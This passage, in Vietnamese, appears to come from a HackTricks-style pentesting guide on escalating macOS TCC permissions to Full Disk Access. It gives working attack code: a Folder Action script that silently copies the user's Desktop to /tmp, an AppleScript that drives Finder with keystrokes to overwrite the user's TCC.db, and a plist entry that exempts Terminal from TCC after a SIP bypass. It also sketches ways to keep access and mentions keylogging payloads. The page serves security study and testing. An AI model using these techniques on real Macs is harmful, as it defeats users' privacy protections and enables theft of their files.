Điều tương tự cũng xảy ra với **ứng dụng Script Editor,** ứng dụng này có thể điều khiển Finder, nhưng bạn không thể dùng AppleScript để buộc nó thực thi một tập lệnh.

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>Tự động hóa (SE) để truy cập một số thư mục TCC

**System Events có thể tạo Folder Actions, và Folder Actions có thể truy cập một số thư mục được TCC bảo vệ** (Desktop, Documents & Downloads), vì vậy có thể dùng một tập lệnh như sau để khai thác hành vi này:

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>Automation (SE) + Accessibility để có FDA

Automation trên **`System Events`** + Accessibility (sử dụng `kTCCServicePostEvent` và `kTCCServiceAccessibility`) cho phép gửi **các lần nhấn phím đến các tiến trình**. Bằng cách này, bạn có thể lợi dụng Finder để thay đổi TCC.db của người dùng hoặc cấp FDA cho một ứng dụng bất kỳ (mặc dù có thể sẽ bị yêu cầu nhập mật khẩu).

Ví dụ về việc dùng Finder để ghi đè TCC.db của người dùng:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility` đến FDA\*

Xem trang này để tìm một số [**payload nhằm khai thác quyền Accessibility**](macos-tcc-payloads.md#accessibility) để nâng quyền lên FDA\* hoặc, chẳng hạn, chạy một keylogger.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client đến FDA**

Nếu bạn có **`kTCCServiceEndpointSecurityClient`**, bạn có FDA. Hết.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File đến FDA

**`kTCCServiceSystemPolicySysAdminFiles`** cho phép **thay đổi** thuộc tính **`NFSHomeDirectory`** của người dùng, qua đó thay đổi thư mục home của họ và cho phép **bỏ qua TCC**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>Cơ sở dữ liệu TCC của người dùng đến FDA

Nếu có **quyền ghi** đối với cơ sở dữ liệu **TCC của người dùng**, bạn **không thể** tự cấp quyền **`FDA`**; chỉ cơ sở dữ liệu hệ thống mới có thể cấp quyền đó.

Nhưng bạn **có thể** **có thể** tự cấp **`Automation rights to Finder`**, rồi khai thác kỹ thuật trước đó để nâng quyền lên FDA\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA đến các quyền TCC**

Tên của **Full Disk Access** trong TCC là **`kTCCServiceSystemPolicyAllFiles`**

Tôi không nghĩ đây thực sự là một cách nâng quyền, nhưng phòng khi bạn thấy hữu ích: Nếu kiểm soát một chương trình có FDA, bạn có thể **sửa đổi cơ sở dữ liệu TCC của người dùng và tự cấp bất kỳ quyền truy cập nào**. Điều này có thể hữu ích như một kỹ thuật duy trì quyền truy cập trong trường hợp bạn mất quyền FDA.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**Bỏ qua SIP để bỏ qua TCC**

**Cơ sở dữ liệu TCC** của hệ thống được **SIP** bảo vệ; vì vậy, chỉ những tiến trình có **các entitlement được chỉ định mới có thể sửa đổi** cơ sở dữ liệu này. Do đó, nếu kẻ tấn công tìm được cách **bỏ qua SIP** đối với một **tệp** (có thể sửa đổi tệp bị SIP hạn chế), họ sẽ có thể:

- **Loại bỏ cơ chế bảo vệ** của một cơ sở dữ liệu TCC và tự cấp mọi quyền TCC. Chẳng hạn, họ có thể khai thác bất kỳ tệp nào sau đây:
  - Cơ sở dữ liệu TCC của hệ thống
  - REG.db
  - MDMOverrides.plist

Tuy nhiên, còn một cách khác để khai thác việc **bỏ qua SIP nhằm bỏ qua TCC**: tệp `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` là danh sách cho phép gồm các ứng dụng cần được miễn trừ khỏi TCC. Vì vậy, nếu kẻ tấn công có thể **loại bỏ cơ chế bảo vệ SIP** đối với tệp này và thêm **ứng dụng của chính mình** vào, ứng dụng đó sẽ có thể bỏ qua TCC.\
Ví dụ, để thêm terminal:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>Các cách vượt qua TCC


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Phân tích chuyên sâu về TCC.db trên macOS - Blog Rainforest QA](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - tập lệnh theo dõi com.apple.macl (Gist của brunerd)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [Theo dõi và xử lý com.apple.macl](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [Vượt qua các biện pháp bảo vệ quyền riêng tư của người dùng bằng TCC trên macOS do vô tình và có chủ đích](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [Thay đổi thư mục home và vượt qua TCC, còn gọi là CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [SQL Injection trong TCC: và vì sao nó (có lẽ) không phải là một rủi ro bảo mật (lần này)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [Vị trí và cách thu thập TCC.db trên macOS](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [Cấu hình App Sandbox trên macOS](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [Quyền truy cập camera](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Các thiết lập payload quản lý thiết bị để kiểm soát chính sách tùy chọn quyền riêng tư cho thiết bị Apple](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [Phân tích một vụ xâm nhập macOS từ mồi nhử đến khi hệ thống bị xâm nhập](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
